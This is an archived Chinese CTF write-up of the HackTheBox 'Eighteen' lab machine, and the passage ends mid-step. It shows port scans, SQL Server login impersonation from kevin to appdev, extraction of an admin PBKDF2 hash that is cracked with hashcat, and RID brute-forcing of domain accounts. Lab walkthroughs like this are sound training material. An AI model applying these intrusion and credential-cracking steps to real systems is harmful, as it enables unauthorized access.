---
title: HTB Eighteen
author: grrchmy
blog_name: 白梦泽
blog_url: https://grrchmy.cn/
source_url: https://grrchmy.cn/2026/09/05/htb-eighteen
published_at: '2026-09-05'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags: []
summary: HTB Eighteen 来自hackthebox。 信息收集 端口扫描： su…
license: 版权归原作者所有
content_hash: sha256:0155221603d849e6261c82def59ad6bad7b2f24b8b58407b770b56b2750a084c
---

> **原文标题**：HTB Eighteen
> **作者 / 博客**：grrchmy（[白梦泽](https://grrchmy.cn/)）
> **原文链接**：<https://grrchmy.cn/2026/09/05/htb-eighteen>
> **发布日期**：2026-09-05 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

![](./images/01.webp)

2026年9月5日2026年9月5日[靶场渗透](https://grrchmy.cn/category/%e9%9d%b6%e5%9c%ba%e6%b8%97%e9%80%8f/)

# HTB Eighteen

来自hackthebox。

## 信息收集

端口扫描：

```bash
sudo nmap --mim=rate 10000 -p- 10.129.63.252

──(qingshu㉿localhost)-[~]
└─$ sudo nmap --min-rate 10000 -p-  10.129.63.252
Starting Nmap 7.99 ( https://nmap.org ) at 2026-09-02 20:02 +0800
Nmap scan report for 10.129.63.252
Host is up (0.48s latency).
Not shown: 65532 filtered tcp ports (no-response)
PORT     STATE SERVICE
80/tcp   open  http
1433/tcp open  ms-sql-s
5985/tcp open  wsman

Nmap done: 1 IP address (1 host up) scanned in 17.08 seconds

sudo nmap -n -Pn -sS --top-ports 10000 --reason --max-retires 2 --scan-delay 1ms
```

以最低10000速率扫描10.129.63.252

对于：

```bash
sudo nmap -n -Pn -sS --top-ports 10000 --reason --max-retires 2 --scan-delay 1ms
```

-n是不做反向DNS解析，-Pn不做主机存货探测，-sS 半开放扫描， –reason 显示推断的原因，–max-retries最大尝试，–scan-delay延迟。

TCP端口详细信息扫描：

```bash
sudo nmap -sT -sV -sC -O -p80,1433,5985,22 10.129.63.252

┌──(qingshu㉿localhost)-[~]
└─$ sudo nmap -sT -sV -sC -O -p22,80,1433,5985 10.129.63.252
[sudo] password for qingshu:
Starting Nmap 7.99 ( https://nmap.org ) at 2026-09-02 20:06 +0800
Nmap scan report for 10.129.63.252
Host is up (0.71s latency).

PORT     STATE    SERVICE  VERSION
22/tcp   filtered ssh
80/tcp   open     http     Microsoft IIS httpd 10.0
|_http-title: Did not follow redirect to http://eighteen.htb/
|_http-server-header: Microsoft-IIS/10.0
1433/tcp open     ms-sql-s Microsoft SQL Server 2022 16.00.1000.00; RTM
| ms-sql-ntlm-info:
|   10.129.63.252:1433:
|     Target_Name: EIGHTEEN
|     NetBIOS_Domain_Name: EIGHTEEN
|     NetBIOS_Computer_Name: DC01
|     DNS_Domain_Name: eighteen.htb
|     DNS_Computer_Name: DC01.eighteen.htb
|     DNS_Tree_Name: eighteen.htb
|_    Product_Version: 10.0.26100
| ms-sql-info:
|   10.129.63.252:1433:
|     Version:
|       name: Microsoft SQL Server 2022 RTM
|       number: 16.00.1000.00
|       Product: Microsoft SQL Server 2022
|       Service pack level: RTM
|       Post-SP patches applied: false
|_    TCP port: 1433
| ssl-cert: Subject: commonName=SSL_Self_Signed_Fallback
| Not valid before: 2026-09-02T18:57:38
|_Not valid after:  2056-09-02T18:57:38
|_ssl-date: 2026-09-02T19:07:40+00:00; +7h00m00s from scanner time.
5985/tcp open     http     Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose
Running (JUST GUESSING): Microsoft Windows 2022 (88%)
OS CPE: cpe:/o:microsoft:windows_server_2022
Aggressive OS guesses: Microsoft Windows Server 2022 (88%)
No exact OS matches for host (test conditions non-ideal).
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
|_clock-skew: mean: 7h00m00s, deviation: 0s, median: 6h59m59s

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 57.39 seconds

sudo nmap -n -Pn -sS -p80,1433,5985,445 -sV -sC -O --version-light --reason --scan-delay 1ms 10.129.63.252

┌─[us-dedivip-3]─[10.10.15.22]─[zeeker001fr@htb-bcxlfidi4d]─[~]
└──╼ [★]$ sudo nmap -n -Pn -p80,1433,5985 -sC -sV -O --version-light --reason --scan-delay 1ms 10.129.63.252
Starting Nmap 7.95 ( https://nmap.org ) at 2026-09-02 21:34 EDT
Nmap scan report for 10.129.63.252
Host is up, received user-set (0.22s latency).

PORT     STATE SERVICE  REASON          VERSION
80/tcp   open  http     syn-ack ttl 127 Microsoft IIS httpd 10.0
|_http-title: Did not follow redirect to http://eighteen.htb/
1433/tcp open  ms-sql-s syn-ack ttl 127 Microsoft SQL Server 2022 16.00.1000.00; RC0+
| ms-sql-ntlm-info:
|   10.129.63.252:1433:
|     Target_Name: EIGHTEEN
|     NetBIOS_Domain_Name: EIGHTEEN
|     NetBIOS_Computer_Name: DC01
|     DNS_Domain_Name: eighteen.htb
|     DNS_Computer_Name: DC01.eighteen.htb
|     DNS_Tree_Name: eighteen.htb
|_    Product_Version: 10.0.26100
| ssl-cert: Subject: commonName=SSL_Self_Signed_Fallback
| Not valid before: 2026-09-02T18:57:38
|_Not valid after:  2056-09-02T18:57:38
|_ssl-date: 2026-09-03T08:35:19+00:00; +7h00m01s from scanner time.
| ms-sql-info:
|   10.129.63.252:1433:
|     Version:
|       name: Microsoft SQL Server 2022 RC0+
|       number: 16.00.1000.00
|       Product: Microsoft SQL Server 2022
|       Service pack level: RC0
|       Post-SP patches applied: true
|_    TCP port: 1433
5985/tcp open  http     syn-ack ttl 127 Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose
Running (JUST GUESSING): Microsoft Windows 2022|2012|2016 (88%)
OS CPE: cpe:/o:microsoft:windows_server_2022 cpe:/o:microsoft:windows_server_2012:r2 cpe:/o:microsoft:windows_server_2016
Aggressive OS guesses: Microsoft Windows Server 2022 (88%), Microsoft Windows Server 2012 R2 (85%), Microsoft Windows Server 2016 (85%)
No exact OS matches for host (test conditions non-ideal).
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
|_clock-skew: mean: 7h00m00s, deviation: 0s, median: 7h00m00s

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 21.77 seconds
```

–version-light是发送操作系统服务探针，更克制一些

大概率是Microsoft Windows 2022，

UDP 扫描：

```bash
sudo nmap -sU --top-ports 100 10.129.63.252

┌──(qingshu㉿localhost)-[~]
└─$ sudo nmap -sU --top-ports 100 10.129.63.252
[sudo] password for qingshu:
Starting Nmap 7.99 ( https://nmap.org ) at 2026-09-03 08:50 +0800
Nmap scan report for 10.129.63.252
Host is up (0.40s latency).
Not shown: 99 open|filtered udp ports (no-response)
PORT   STATE SERVICE
53/udp open  domain

Nmap done: 1 IP address (1 host up) scanned in 23.45 seconds

┌─[us-dedivip-3]─[10.10.15.22]─[zeeker001fr@htb-bcxlfidi4d]─[~]
└──╼ [★]$ sudo nmap -n -Pn --top-ports 10000 --reason --scan-delay 1ms --max-retries 2 10.129.63.252
Starting Nmap 7.95 ( https://nmap.org ) at 2026-09-02 21:36 EDT
Nmap scan report for 10.129.63.252
Host is up, received user-set (0.22s latency).
Not shown: 8374 filtered tcp ports (no-response)
PORT     STATE SERVICE  REASON
80/tcp   open  http     syn-ack ttl 127
1433/tcp open  ms-sql-s syn-ack ttl 127
5985/tcp open  wsman    syn-ack ttl 127

Nmap done: 1 IP address (1 host up) scanned in 64.35 seconds
```

53udp管理域名的服务。

漏洞脚本扫描：

```bash
sudo nmap --script=vuln -p80,1433,5985
```

做一下域名绑定：

```bash
sudo nano /etc/hosts
10.129.63.252 eighteen.htb
```

检查80端口：

```bash
──(qingshu㉿localhost)-[~]
└─$ curl eighteen.htb
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Welcome - eighteen.htb</title>
    <link rel="stylesheet" href="/static/css/style.css">
</head>
<body>
    <nav class="navbar">
        <div class="container">
            <div class="nav-brand">
                <a href="/features">Eighteen</a>
            </div>
            <ul class="nav-menu">
                <li><a href="/features">Features</a></li>

                    <li><a href="/login">Login</a></li>
                    <li><a href="/register" class="btn-primary">Register</a></li>

            </ul>
        </div>
    </nav>

    <main>

<div class="hero">
    <div class="container">
        <h1>Take Control of Your Financial Future</h1>
        <p class="hero-subtitle">Plan your income, track expenses, and build wealth with eighteen.htb</p>
        <div class="hero-buttons">
            <a href="/register" class="btn btn-large btn-primary">Get Started Free</a>
            <a href="/features" class="btn btn-large btn-secondary">Learn More</a>
        </div>
    </div>
</div>

<div class="container">
    <section class="features">
        <h2>Why Choose eighteen.htb?</h2>
        <div class="feature-grid">
            <div class="feature-card">
                <h3>Income Management</h3>
                <p>Track your monthly and yearly salary with ease</p>
            </div>
            <div class="feature-card">
                <h3>Expense Tracking</h3>
                <p>Categorize expenses as fixed amounts or percentages</p>
            </div>
            <div class="feature-card">
                <h3>Smart Allocation</h3>
                <p>Automatically calculate savings and investment opportunities</p>
            </div>
            <div class="feature-card">
                <h3>Visual Insights</h3>
                <p>See your financial picture at a glance</p>
            </div>
        </div>
    </section>
</div>

    </main>

    <footer>
        <div class="container">
            <p>&copy; 2025 eighteen.htb - Financial Planning Made Simple</p>
        </div>
    </footer>
</body>
</html>
```

登录，注册服务：

![image-20260903090800443](./images/02.webp)

登录注册，从功能来看，这是一个管理财务的web应用：

![image-20260903091137712](./images/03.webp)

导航栏有admin字样，普通用户不允许访问。

![image-20260903091508220](./images/04.webp)

htb给了一对登录凭据：

```bash
As is common in real life Windows penetration tests, you will start the Eighteen box with credentials for the following account: kevin / iNa2we6haRj2gaw!
```

无效登录。

可能是数据库用户及其密码。也可能是本地windows凭据。：

```bash
nxc --help
Available Protocols:
  {smb,mssql,vnc,ldap,rdp,ftp,ssh,wmi,nfs,winrm}
    smb                 own stuff using SMB
    mssql               own stuff using MSSQL
    vnc                 own stuff using VNC
    ldap                own stuff using LDAP
    rdp                 own stuff using RDP
    ftp                 own stuff using FTP
    ssh                 own stuff using SSH
    wmi                 own stuff using WMI
    nfs                 own stuff using NFS
    winrm               own stuff using WINRM
```

**WinRM**（全称 **Windows Remote Management**，Windows 远程管理）是微软提供的一种基于标准协议的 Web 服务，允许系统管理员远程管理和配置 Windows 操作系统。

```bash
┌─[us-dedivip-3]─[10.10.15.22]─[zeeker001fr@htb-bcxlfidi4d]─[~]
└──╼ [★]$ nxc winrm eighteen.htb -u 'kevin' -p 'iNa2we6haRj2gaw!'
WINRM       10.129.63.252   5985   DC01             [*] Windows 11 / Server 2025 Build 26100 (name:DC01) (domain:eighteen.htb)
WINRM       10.129.63.252   5985   DC01             [-] eighteen.htb\kevin:iNa2we6haRj2gaw!
```

mssql:

```bash
┌─[us-dedivip-3]─[10.10.15.22]─[zeeker001fr@htb-bcxlfidi4d]─[~]
└──╼ [★]$ nxc mssql eighteen.htb -u kevin -p 'iNa2we6haRj2gaw!' --local-auth
MSSQL       10.129.63.252   1433   DC01             [*] Windows 11 / Server 2025 Build 26100 (name:DC01) (domain:eighteen.htb) (EncryptionReq:False)
MSSQL       10.129.63.252   1433   DC01             [+] DC01\kevin:iNa2we6haRj2gaw!
┌─[us-dedivip-3]─[10.10.15.22]─[zeeker001fr@htb-bcxlfidi4d]─[~]
└──╼ [★]$
```

从响应来看，机器是`Windows 11 / Server 2025 Build 26100`

是mssql服务的凭据。

认证登录到mssql:

```bash
┌─[us-dedivip-3]─[10.10.15.22]─[zeeker001fr@htb-bcxlfidi4d]─[~]
└──╼ [★]$ impacket-mssqlclient eighteen.htb/kevin:'iNa2we6haRj2gaw!'@eighteen.htb
Impacket v0.12.0 - Copyright Fortra, LLC and its affiliated companies

[*] Encryption required, switching to TLS
[*] ENVCHANGE(DATABASE): Old Value: master, New Value: master
[*] ENVCHANGE(LANGUAGE): Old Value: , New Value: us_english
[*] ENVCHANGE(PACKETSIZE): Old Value: 4096, New Value: 16192
[*] INFO(DC01): Line 1: Changed database context to 'master'.
[*] INFO(DC01): Line 1: Changed language setting to us_english.
[*] ACK: Result: 1 - Microsoft SQL Server (160 3232)
[!] Press help for extra shell commands
SQL (kevin  guest@master)>
```

帮助：

```bash
SQL (kevin  guest@master)> help

    lcd {path}                 - changes the current local directory to {path}
    exit                       - terminates the server process (and this session)
    enable_xp_cmdshell         - you know what it means
    disable_xp_cmdshell        - you know what it means
    enum_db                    - enum databases
    enum_links                 - enum linked servers
    enum_impersonate           - check logins that can be impersonated
    enum_logins                - enum login users
    enum_users                 - enum current db users
    enum_owner                 - enum db owner
    exec_as_user {user}        - impersonate with execute as user
    exec_as_login {login}      - impersonate with execute as login
    xp_cmdshell {cmd}          - executes cmd using xp_cmdshell
    xp_dirtree {path}          - executes xp_dirtree on the path
    sp_start_job {cmd}         - executes cmd using the sql server agent (blind)
    use_link {link}            - linked server to use (set use_link localhost to go back to local or use_link .. to get back one step)
    ! {cmd}                    - executes a local shell cmd
    show_query                 - show query
    mask_query                 - mask query
```

xp_cmdshell：

```bash
SQL (kevin  guest@master)> xp_cmdshell whoami
ERROR(DC01): Line 1: The EXECUTE permission was denied on the object 'xp_cmdshell', database 'mssqlsystemresource', schema 'sys'.
SQL (kevin  guest@master)>
```

权限不允许。

enum_impersonate – check logins that can be impersonated：

```bash
SQL (kevin  guest@master)> enum_impersonate
execute as   database   permission_name   state_desc   grantee   grantor
----------   --------   ---------------   ----------   -------   -------
b'LOGIN'     b''        IMPERSONATE       GRANT        kevin     appdev
```

检查可模拟登录的用户，kevin用户当前被映射成低权限guest，可以模拟登录appdev用户，可能权限要高一点,枚举登录用户：

```bash
SQL (kevin  guest@master)> enum_logins
name     type_desc   is_disabled   sysadmin   securityadmin   serveradmin   setupadmin   processadmin   diskadmin   dbcreator   bulkadmin
------   ---------   -----------   --------   -------------   -----------   ----------   ------------   ---------   ---------   ---------
sa       SQL_LOGIN             0          1               0             0            0              0           0           0           0

kevin    SQL_LOGIN             0          0               0             0            0              0           0           0           0

appdev   SQL_LOGIN             0          0               0             0            0              0           0           0           0

SQL (kevin  guest@master)>
```

sa有管理员权限。

枚举数据库：

```bash
SQL (kevin  guest@master)> enum_db
name                is_trustworthy_on
-----------------   -----------------
master                              0

tempdb                              0

model                               0

msdb                                1

financial_planner                   0
```

网页web对应financial_planner，选择：

```bash
SQL (kevin  guest@master)> use financial_planner
ERROR(DC01): Line 1: The server principal "kevin" is not able to access the database "financial_planner" under the current security context.
SQL (kevin  guest@master)>
```

模拟登录appdev以获得权限：

```bash
SQL (kevin  guest@master)> exec_as_login appdev
SQL (appdev  appdev@master)> use financial_planner
ENVCHANGE(DATABASE): Old Value: master, New Value: financial_planner
INFO(DC01): Line 1: Changed database context to 'financial_planner'.
```

查看数据库用户：

```bash
select name from sysobjects

SQL (appdev  appdev@financial_planner)> select name from sysobjects
name
------------------------------
users

PK__users__3213E83F94E374A1

UQ__users__AB6E6164CD0BCC05

UQ__users__F3DBC572D2631278

DF__users__is_admin__398D8EEE

incomes

PK__incomes__3213E83F657C29D5

FK__incomes__user_id__3C69FB99

expenses

PK__expenses__3213E83F1000BE6C

CK__expenses__type__3F466844

FK__expenses__user_i__403A8C7D

allocations

PK__allocati__3213E83FF8013C47

FK__allocatio__user___4316F928

analytics

PK__analytic__3213E83F7AEC5CA8

visits

PK__visits__3213E83FF090DB70

QueryNotificationErrorsQueue

queue_messages_1977058079

EventNotificationErrorsQueue

queue_messages_2009058193

ServiceBrokerQueue

queue_messages_2041058307
```

有users，查看：

```bash
SQL (appdev  appdev@financial_planner)> select * from users
  id   full_name   username   email                password_hash                                                                                            is_admin   created_at
----   ---------   --------   ------------------   ------------------------------------------------------------------------------------------------------   --------   ----------
1002   admin       admin      [email protected]   pbkdf2:sha256:600000$AMtzteQIG7yAbZIa$0673ad90a0b4afb19d662336f0fce3a9edd0b7b19193717be28ce4d66c887133          1   2025-10-29 05:39:03

SQL (appdev  appdev@financial_planner)>
```

```bash
pbkdf2:sha256:600000$AMtzteQIG7yAbZIa$0673ad90a0b4afb19d662336f0fce3a9edd0b7b19193717be28ce4d66c887133
```

Python **Flask / Werkzeug** 框架中 `generate_password_hash()` 函数生成的标准密码哈希格式

将盐指转化为base64:

```bash
┌─[us-dedivip-3]─[10.10.15.22]─[zeeker001fr@htb-gbtutjnwsz-htb-cloud-com]─[~]
└──╼ [★]$ echo -n 'AMtzteQIG7yAbZIa' |base64
QU10enRlUUlHN3lBYlpJYQ==
```

将盐后面的hex转为10进制base64存入新的hash串:

```bash
┌─[us-dedivip-3]─[10.10.15.22]─[zeeker001fr@htb-gbtutjnwsz-htb-cloud-com]─[~]
└──╼ [★]$ cat admin_passwd_hash
pbkdf2:sha256:600000$QU10enRlUUlHN3lBYlpJYQ==$BnOtkKC0r7GdZiM28Pzjqe3Qt7GRk3F74ozk1myIcTM=┌─[us-dedivip-3]─[10.10.15.22]─[zeeker001fr@htb-gbtutjnwsz-htb-cloud-com]─[~]
└──╼ [★]$
```

使用hashcat爆破密码：

```bash
┌─[us-dedivip-3]─[10.10.15.22]─[zeeker001fr@htb-gbtutjnwsz-htb-cloud-com]─[~]
└──╼ [★]$ hashcat -hh |grep -i pbkdf2
  11900 | PBKDF2-HMAC-MD5                                            | Generic KDF
  12000 | PBKDF2-HMAC-SHA1                                           | Generic KDF
  10900 | PBKDF2-HMAC-SHA256                                         | Generic KDF
  12100 | PBKDF2-HMAC-SHA512                                         | Generic KDF
   2500 | WPA-EAPOL-PBKDF2                                           | Network Protocol
  22000 | WPA-PBKDF2-PMKID+EAPOL                                     | Network Protocol
  16800 | WPA-PMKID-PBKDF2                                           | Network Protocol
  12800 | MS-AzureSync PBKDF2-HMAC-SHA256                            | Operating System
   9200 | Cisco-IOS $8$ (PBKDF2-SHA256)                              | Operating System
   7100 | macOS v10.8+ (PBKDF2-SHA512)                               | Operating System
  10901 | RedHat 389-DS LDAP (PBKDF2-HMAC-SHA256)                    | FTP, HTTP, SMTP, LDAP Server
  27400 | VMware VMX (PBKDF2-HMAC-SHA1 + AES-256-CBC)                | Full-Disk Encryption (FDE)
  27500 | VirtualBox (PBKDF2-HMAC-SHA256 & AES-128-XTS)              | Full-Disk Encryption (FDE)
  27600 | VirtualBox (PBKDF2-HMAC-SHA256 & AES-256-XTS)              | Full-Disk Encryption (FDE)
  21600 | Web2py pbkdf2-sha512                                       | Framework
  10000 | Django (PBKDF2-SHA256)                                     | Framework
  12001 | Atlassian (PBKDF2-HMAC-SHA1)                               | Framework
  20200 | Python passlib pbkdf2-sha512                               | Framework
  20300 | Python passlib pbkdf2-sha256                               | Framework
  20400 | Python passlib pbkdf2-sha1                                 | Framework
  24410 | PKCS#8 Private Keys (PBKDF2-HMAC-SHA1 + 3DES/AES)          | Private Key
  24420 | PKCS#8 Private Keys (PBKDF2-HMAC-SHA256 + 3DES/AES)        | Private Key
  23200 | XMPP SCRAM PBKDF2-SHA1                                     | Instant Messaging Service
  22600 | Telegram Desktop < v2.1.14 (PBKDF2-HMAC-SHA1)              | Instant Messaging Service
  24500 | Telegram Desktop >= v2.1.14 (PBKDF2-HMAC-SHA512)           | Instant Messaging Service
  29600 | Terra Station Wallet (AES256-CBC(PBKDF2($pass)))           | Cryptocurrency Wallet
  16300 | Ethereum Pre-Sale Wallet, PBKDF2-HMAC-SHA256               | Cryptocurrency Wallet
  15600 | Ethereum Wallet, PBKDF2-HMAC-SHA256                        | Cryptocurrency Wallet
```

只保留sha256:

```bash
  10900 | PBKDF2-HMAC-SHA256                                         | Generic KDF

  10000 | Django (PBKDF2-SHA256)                                     | Framework
```

10000模式例子：

```bash
┌─[us-dedivip-3]─[10.10.15.22]─[zeeker001fr@htb-gbtutjnwsz-htb-cloud-com]─[~]
└──╼ [★]$ hashcat --example -m 10000
hashcat (v6.2.6) starting in hash-info mode

Hash Info:
==========

Hash mode #10000
  Name................: Django (PBKDF2-SHA256)
  Category............: Framework
  Slow.Hash...........: Yes
  Password.Len.Min....: 0
  Password.Len.Max....: 256
  Salt.Type...........: Embedded
  Salt.Len.Min........: 0
  Salt.Len.Max........: 256
  Kernel.Type(s)......: pure
  Example.Hash.Format.: plain
  Example.Hash........: pbkdf2_sha256$10000$1135411628$bFYX62rfJobJ07VwrUMXfuffLfj2RDM2G6/BrTrUWkE=
  Example.Pass........: hashcat
  Benchmark.Mask......: ?b?b?b?b?b?b?b
  Autodetect.Enabled..: Yes
  Self.Test.Enabled...: Yes
  Potfile.Enabled.....: Yes
  Custom.Plugin.......: No
  Plaintext.Encoding..: ASCII, HEX
```

10900：

```bash
─[us-dedivip-3]─[10.10.15.22]─[zeeker001fr@htb-gbtutjnwsz-htb-cloud-com]─[~]
└──╼ [★]$ hashcat --example -m 10900
hashcat (v6.2.6) starting in hash-info mode

Hash Info:
==========

Hash mode #10900
  Name................: PBKDF2-HMAC-SHA256
  Category............: Generic KDF
  Slow.Hash...........: Yes
  Password.Len.Min....: 0
  Password.Len.Max....: 256
  Salt.Type...........: Embedded
  Salt.Len.Min........: 0
  Salt.Len.Max........: 256
  Kernel.Type(s)......: pure
  Example.Hash.Format.: plain
  Example.Hash........: sha256:1000:NjI3MDM3:vVfavLQL9ZWjg8BUMq6/FB8FtpkIGWYk
  Example.Pass........: hashcat
  Benchmark.Mask......: ?b?b?b?b?b?b?b
  Autodetect.Enabled..: Yes
  Self.Test.Enabled...: Yes
  Potfile.Enabled.....: Yes
  Custom.Plugin.......: No
  Plaintext.Encoding..: ASCII, HEX
```

正好10900：

```bash
┌─[us-dedivip-3]─[10.10.15.22]─[zeeker001fr@htb-gbtutjnwsz-htb-cloud-com]─[~]
└──╼ [★]$ hashcat -m 10900 -a 0 /usr/share/wordlists/rockyou.txt
Hashfile 'admin_passwd_hash' on line 1 (pbkdf2...ZiM28Pzjqe3Qt7GRk3F74ozk1myIcTM=): Separator unmatched
No hashes loaded.
```

把$符号修改为”:”

将前缀删除，符合例子：

```bash
┌─[us-dedivip-3]─[10.10.15.22]─[zeeker001fr@htb-gbtutjnwsz-htb-cloud-com]─[~]
└──╼ [★]$ cat admin_passwd_hash
sha256:600000:QU10enRlUUlHN3lBYlpJYQ==:BnOtkKC0r7GdZiM28Pzjqe3Qt7GRk3F74ozk1myIcTM=
```

成功：

```bash
sha256:600000:QU10enRlUUlHN3lBYlpJYQ==:BnOtkKC0r7GdZiM28Pzjqe3Qt7GRk3F74ozk1myIcTM=:iloveyou1
```

![image-20260903205002714](./images/05.webp)

拿密码去登录网页,admin/iloveyou1,/admin路径为信息看板，无执行能力。

使用nxc通过RID枚举windows用户：

```bash
┌─[us-dedivip-3]─[10.10.15.22]─[zeeker001fr@htb-gbtutjnwsz-htb-cloud-com]─[~]
└──╼ [★]$ nxc mssql -u 'kevin' -p 'iNa2we6haRj2gaw!' --local-auth --rid-brute 3000 eighteen.htb
MSSQL       10.129.64.101   1433   DC01             [*] Windows 11 / Server 2025 Build 26100 (name:DC01) (domain:eighteen.htb) (EncryptionReq:False)
MSSQL       10.129.64.101   1433   DC01             [+] DC01\kevin:iNa2we6haRj2gaw!
MSSQL       10.129.64.101   1433   DC01             498: EIGHTEEN\Enterprise Read-only Domain Controllers
MSSQL       10.129.64.101   1433   DC01             500: EIGHTEEN\Administrator
MSSQL       10.129.64.101   1433   DC01             501: EIGHTEEN\Guest
MSSQL       10.129.64.101   1433   DC01             502: EIGHTEEN\krbtgt
MSSQL       10.129.64.101   1433   DC01             512: EIGHTEEN\Domain Admins
MSSQL       10.129.64.101   1433   DC01             513: EIGHTEEN\Domain Users
MSSQL       10.129.64.101   1433   DC01             514: EIGHTEEN\Domain Guests
MSSQL       10.129.64.101   1433   DC01             515: EIGHTEEN\Domain Computers
MSSQL       10.129.64.101   1433   DC01             516: EIGHTEEN\Domain Controllers
MSSQL       10.129.64.101   1433   DC01             517: EIGHTEEN\Cert Publishers
MSSQL       10.129.64.101   1433   DC01             518: EIGHTEEN\Schema Admins
MSSQL       10.129.64.101   1433   DC01             519: EIGHTEEN\Enterprise Admins
MSSQL       10.129.64.101   1433   DC01             520: EIGHTEEN\Group Policy Creator Owners
MSSQL       10.129.64.101   1433   DC01             521: EIGHTEEN\Read-only Domain Controllers
MSSQL       10.129.64.101   1433   DC01             522: EIGHTEEN\Cloneable Domain Controllers
MSSQL       10.129.64.101   1433   DC01             525: EIGHTEEN\Protected Users
MSSQL       10.129.64.101   1433   DC01             526: EIGHTEEN\Key Admins
MSSQL       10.129.64.101   1433   DC01             527: EIGHTEEN\Enterprise Key Admins
MSSQL       10.129.64.101   1433   DC01             528: EIGHTEEN\Forest Trust Accounts
MSSQL       10.129.64.101   1433   DC01             529: EIGHTEEN\External Trust Accounts
MSSQL       10.129.64.101   1433   DC01             553: EIGHTEEN\RAS and IAS Servers
MSSQL       10.129.64.101   1433   DC01             571: EIGHTEEN\Allowed RODC Password Replication Group
MSSQL       10.129.64.101   1433   DC01             572: EIGHTEEN\Denied RODC Password Replication Group
MSSQL       10.129.64.101   1433   DC01             1000: EIGHTEEN\DC01$
MSSQL       10.129.64.101   1433   DC01             1101: EIGHTEEN\DnsAdmins
MSSQL       10.129.64.101   1433   DC01             1102: EIGHTEEN\DnsUpdateProxy
MSSQL       10.129.64.101   1433   DC01             1601: EIGHTEEN\mssqlsvc
MSSQL       10.129.64.101   1433   DC01             1602: EIGHTEEN\SQLServer2005SQLBrowserUser$DC01
MSSQL       10.129.64.101   1433   DC01             1603: EIGHTEEN\HR
MSSQL       10.129.64.101   1433   DC01             1604: EIGHTEEN\IT
MSSQL       10.129.64.101   1433   DC01             1605: EIGHTEEN\Finance
MSSQL       10.129.64.101   1433   DC01             1606: EIGHTEEN\jamie.dunn
MSSQL       10.129.64.101   1433   DC01             1607: EIGHTEEN\jane.smith
MSSQL       10.129.64.101   1433   DC01             1608: EIGHTEEN\alice.jones
MSSQL       10.129.64.101   1433   DC01             1609: EIGHTEEN\adam.scott
MSSQL       10.129.64.101   1433   DC01             1610: EIGHTEEN\bob.brown
MSSQL       10.129.64.101   1433   DC01             1611: EIGHTEEN\carol.white
MSSQL       10.129.64.101   1433   DC01             1612: EIGHTEEN\dave.green
```

的确有很多用户：

```bash
MSSQL       10.129.64.101   1433   DC01             498: EIGHTEEN\Enterprise Read-only Domain Controllers
MSSQL       10.129.64.101   1433   DC01             500: EIGHTEEN\Administrator
MSSQL       10.129.64.101   1433   DC01             501: EIGHTEEN\Guest
MSSQL       10.129.64.101   1433   DC01             502: EIGHTEEN\krbtgt
MSSQL       10.129.64.101   1433   DC01             512: EIGHTEEN\Domain Admins
MSSQL       10.129.64.101   1433   DC01             513: EIGHTEEN\Domain Users
MSSQL       10.129.64.101   1433   DC01             514: EIGHTEEN\Domain Guests
MSSQL       10.129.64.101   1433   DC01             515: EIGHTEEN\Domain Computers
MSSQL       10.129.64.101   1433   DC01             516: EIGHTEEN\Domain Controllers
MSSQL       10.129.64.101   1433   DC01             517: EIGHTEEN\Cert Publishers
MSSQL       10.129.64.101   1433   DC01             518: EIGHTEEN\Schema Admins
MSSQL       10.129.64.101   1433   DC01             519: EIGHTEEN\Enterprise Admins
MSSQL       10.129.64.101   1433   DC01             520: EIGHTEEN\Group Policy Creator Owners
MSSQL       10.129.64.101   1433   DC01             521: EIGHTEEN\Read-only Domain Controllers
MSSQL       10.129.64.101   1433   DC01             522: EIGHTEEN\Cloneable Domain Controllers
MSSQL       10.129.64.101   1433   DC01             525: EIGHTEEN\Protected Users
MSSQL       10.129.64.101   1433   DC01             526: EIGHTEEN\Key Admins
MSSQL       10.129.64.101   1433   DC01             527: EIGHTEEN\Enterprise Key Admins
MSSQL       10.129.64.101   1433   DC01             528: EIGHTEEN\Forest Trust Accounts
MSSQL       10.129.64.101   1433   DC01             529: EIGHTEEN\External Trust Accounts
MSSQL       10.129.64.101   1433   DC01             553: EIGHTEEN\RAS and IAS Servers
MSSQL       10.129.64.101   1433   DC01             571: EIGHTEEN\Allowed RODC Password Replication Group
MSSQL       10.129.64.101   1433   DC01             572: EIGHTEEN\Denied RODC Password Replication Group
MSSQL       10.129.64.101   1433   DC01             1000: EIGHTEEN\DC01$
MSSQL       10.129.64.101   1433   DC01             1101: EIGHTEEN\DnsAdmins
MSSQL       10.129.64.101   1433   DC01             1102: EIGHTEEN\DnsUpdateProxy
MSSQL       10.129.64.101   1433   DC01             1601: EIGHTEEN\mssqlsvc
MSSQL       10.129.64.101   1433   DC01             1602: EIGHTEEN\SQLServer2005SQLBrowserUser$DC01
MSSQL       10.129.64.101   1433   DC01             1603: EIGHTEEN\HR
MSSQL       10.129.64.101   1433   DC01             1604: EIGHTEEN\IT
MSSQL       10.129.64.101   1433   DC01             1605: EIGHTEEN\Finance
MSSQL       10.129.64.101   1433   DC01             1606: EIGHTEEN\jamie.dunn
MSSQL       10.129.64.101   1433   DC01             1607: EIGHTEEN\jane.smith
MSSQL       10.129.64.101   1433   DC01             1608: EIGHTEEN\alice.jones
MSSQL       10.129.64.101   1433   DC01             1609: EIGHTEEN\adam.scott
MSSQL       10.129.64.101   1433   DC01             1610: EIGHTEEN\bob.brown
MSSQL       10.129.64.101   1433   DC01             1611: EIGHTEEN\carol.white
MSSQL       10.129.64.101   1433   DC01             1612: EIGHTEEN\dave.green
```

把用户拿出来：

```bash
